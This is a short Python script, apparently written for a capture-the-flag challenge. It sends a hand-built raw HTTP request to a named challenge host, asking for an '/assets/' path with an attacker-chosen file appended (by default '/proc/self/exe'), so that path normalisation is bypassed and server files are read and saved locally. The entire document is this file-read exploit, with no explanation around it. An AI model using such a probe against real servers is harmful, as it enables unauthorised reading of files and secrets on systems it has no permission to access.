import socket, sys

HOST="worker01.flag4jobs.live"; PORT=12582
path=sys.argv[1] if len(sys.argv)>1 else "/proc/self/exe"
req_path = "/assets/"+path if not path.startswith("/") else "/assets/"+path
raw=(f"GET {req_path} HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n").encode()
s=socket.create_connection((HOST,PORT),5); s.sendall(raw)
data=b""
s.settimeout(3)
try:
    while True:
        c=s.recv(65536)
        if not c: break
        data+=c
except socket.timeout:
    pass
s.close()
head,body=data.split(b"\r\n\r\n",1)
open("/tmp/remote.bin","wb").write(body)
print("status head:", head[:80])
print("body len:", len(body))